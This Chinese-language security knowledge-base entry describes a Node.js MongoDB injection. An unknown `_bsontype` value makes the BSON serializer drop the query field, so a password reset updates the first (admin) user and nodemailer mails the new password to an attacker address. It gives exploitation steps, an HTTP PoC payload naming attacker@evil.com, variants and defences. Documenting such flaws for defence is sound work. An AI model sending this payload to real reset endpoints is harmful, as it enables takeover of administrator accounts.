---
id: web-nodejs-mongodb-bson-unknown-bsontype-empty-query-takeover
title: Node.js MongoDB 查询对象注入：不存在的 _bsontype 使条件不被序列化，findOne({}) 命中第一个用户，nodemailer address 对象把新密码寄给攻击者
type: scenario
domain: web
path: web/nodejs
technique: bson-unknown-bsontype-empty-query-first-user-takeover
tags:
- nodejs
- mongodb
- bson
- bsontype
- object-injection
- nosql
- account-takeover
- nodemailer
- password-reset
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1217
  verified_at: '2026-12-14T05:29:59+08:00'
  notes: 已对照原文与7张截图核对：ObjectId.isValid鸭子类型(length/toHexString)、bson按_bsontype分派、未知_bsontype致字段不被序列化得findOne({})、nodemailer对象address收件人、payload结构均一致；bson V1.0.4为原文审计代码版本非受影响版本声明，未设affected_versions；未复现
url: /docs/web/nodejs/web-nodejs-mongodb-bson-unknown-bsontype-empty-query-takeover/
draft: false
kb_aliases:
- _bsontype 空查询
- BSON 序列化类型混淆
- findOne({}) 选中第一个用户
- MongoDB 对象注入
- nodemailer address 收件人
- 密码重置账号接管
---

## 一句话结论

Node.js 应用把 JSON 请求体里的对象直接当查询条件传给 MongoDB 时，官方驱动使用的 js-bson 序列化器按 `value['_bsontype']` 分派序列化分支；攻击者传入一个 `_bsontype` 为任意不存在类型的对象（如 `{"email":{"address":"attacker@evil.com","_bsontype":"a"}}`），所有已知类型分支都不匹配、普通对象分支又因 `_bsontype` 非空被跳过，该字段根本不被序列化，查询条件变成空文档 `{}`；`findOne({})` 返回集合第一个文档（通常是 admin），后续 `updateOne` 同样命中它完成改密，而 nodemailer 把含 `address` 属性的对象当作收件人，新密码被发送到攻击者邮箱，实现第一个用户的账号接管。

## 原理

- **未校验的 JSON 对象直达查询**：找回密码等接口常见写法是 `findOne({ email: ctx.request.body.email })`、`updateOne({ email: ctx.request.body.email }, {$set:{password}})`，框架把 JSON 解析成 JS 对象后没有做 `typeof === 'string'` 之类的类型校验。
- **js-bson 按 `_bsontype` 分派**：序列化器判断 `type == 'object' && value['_bsontype'] == null` 才走普通对象序列化；`Decimal128`、`Long`、`Double`、`Code`、`Binary`、`Symbol`、`DBRef`、`BSONRegExp`、`Int32`、`MaxKey` 等分支各匹配固定字符串。攻击者给对象塞一个不在列表里的 `_bsontype`（如 `"a"`），所有分支都不命中，这个键/值就被静默跳过。
- **查询条件被清空**：字段没有写入 BSON 文档，最终查询文档是 `{}`；MongoDB 的 `findOne({})` 返回集合中的第一个文档，`updateOne({})` 更新第一个文档。业务代码通常先查用户、再按同一条件改密，两步都命中同一个（第一个）用户。
- **为什么是 admin**：文章指出常见系统中第一个注册/内置用户往往是 admin，空条件恰好选中它，构成“任意改第一个用户密码”。
- **nodemailer 的隐藏收件人语义**：`transporter.sendMail({to: ctx.request.body.email, ...})` 中，nodemailer 的地址解析对“带 `address` 属性的对象”直接采用该 `address` 作为收件地址（未在官方文档说明）；因此请求里的 email 对象既充当空查询条件，又充当攻击者可控的收件人，新密码明文发到攻击者邮箱。
- **同源变体（ObjectId 路径）**：当 id 先经过 `new ObjectId(id)` 时，`ObjectID.isValid`/构造函数用 `id.length`、`id.toHexString` 鸭子类型判断，非字符串对象可以带着这些属性穿过转换、原样进入查询，随后同样被 BSON 序列化丢弃，得到 `findOne({})` 效果。
- **根因**：JS 是弱类型语言，对象/数组可以伪装成标量；BSON 序列化器按对象内部属性（`_bsontype`）分派而非按运行时类型强校验，二者叠加让攻击者能从查询条件里“删除”字段。

## 触发条件

- Node.js 应用使用 MongoDB 官方驱动/js-bson（原文针对 bson 1.0.4 分支），并把请求体 JSON 中的对象直接作为查询条件。
- 接口接受 `Content-Type: application/json`（或能把表单参数解析成嵌套对象/数组的解析器），未对字段做严格类型校验（只接受字符串）。
- 存在“按条件查用户 → 改密/发新密码”的流程，且第一个文档是特权用户（admin）。
- 新密码通过 nodemailer 发送给同一个用户输入值，且版本行为符合“对象含 address 即采用该地址”。

## 利用步骤

1. 找到接受 JSON 的找回密码/改密接口，确认其把 email 等字段原样传给 `findOne`/`updateOne`。
2. 构造 `email` 为对象：`{"address":"attacker@evil.com","_bsontype":"a"}`，`_bsontype` 取任意不存在于序列化器分支的字符串。
3. 提交请求；服务端查询条件被序列化为 `{}`，命中第一个用户（通常 admin）并更新其密码，随后 nodemailer 把新密码邮件发到 `address` 指定的邮箱。
4. 用收到的新密码登录 admin 账号，完成接管。
5. 若入口先做 `new ObjectId(id)`，改用带 `length`/`toHexString` 属性的对象尝试同样的空条件效果。

## PoC

```http
POST /reset-password HTTP/1.1
Content-Type: application/json

{"email":{"address":"attacker@evil.com","_bsontype":"a"}}
```

服务端等价逻辑：

```javascript
const user = await getMongoRepository(User).findOne({ email: ctx.request.body.email });
// 查询条件序列化为 {} → user = 第一个文档（admin）
await getMongoRepository(User).updateOne({ email: ctx.request.body.email }, { $set: { password: passhash } });
// 同样命中第一个文档；transporter.sendMail({to: ctx.request.body.email, text: 'Your new password: ' + newpass})
// to 是带 address 的对象 → 邮件发往 attacker@evil.com
```

说明：原文以该链路完成“任意修改第一个用户密码”，新密码发送到攻击者邮箱；未在本机复现。

## 变体与关联

- 同源：ObjectId 鸭子类型绕过（`id.length`/`toHexString`）后对象进入查询，再被 BSON 丢弃——原文中的 ObjectId 输入场景。
- 相邻 NoSQL 注入：[[web-nodejs-strapi-password-reset-nosql-injection]]（`{"$gt":0}` 操作符命中管理员）、[[web-nodejs-mongodb-json-operator-injection-prefix-oracle]]（操作符/正则前缀 oracle）、[[web-generic-sqli-mongodb-expr-function-json-injection-blind]]（`$expr/$function` 盲注）、[[web-generic-sqli-mongodb-where-javascript-injection]]。
- 变体：`_bsontype` 取其它未注册字符串；把对象放进 `$or`/数组等位置让更多条件失效；结合 class-validator 的 `__proto__` 跳过（见 [[web-nodejs-class-validator-proto-key-validation-skip]]）让对象通过 DTO 校验。
- 边界：接口把字段强转字符串、只接受 `typeof string`、或驱动/bson 版本修复了未知 `_bsontype` 的处理；第一个用户不是特权账号；邮件发送使用数据库里存的邮箱而不是请求值；有二次确认（旧密码/验证码）时，接管链需要额外条件。

## 检测与防御

- 对所有进入查询的用户值做严格类型校验（只允许 string/number/boolean），拒绝对象与数组；必要时用 `$eq` 把值包装为字面量。
- 查询前显式转换：`const email = String(req.body.email)`；不要直接把 `req.body` 对象透传给 ORM/驱动。
- 改密/重置流程使用不可猜测的一次性 token 定位用户，不要用可注入的“条件对象”；更新后再按唯一 ID 操作。
- 邮件收件人只使用数据库中已校验的用户邮箱，绝不使用请求里回传的 email 值；对 nodemailer 的 `to` 强制 `String()`。
- 检测：请求体出现 `_bsontype`、`$` 开头键或对象类型的 email/id；MongoDB 慢查询/审计中出现空条件 `{}` 的 find/update；短时间内“重置密码→异地登录”的行为链。
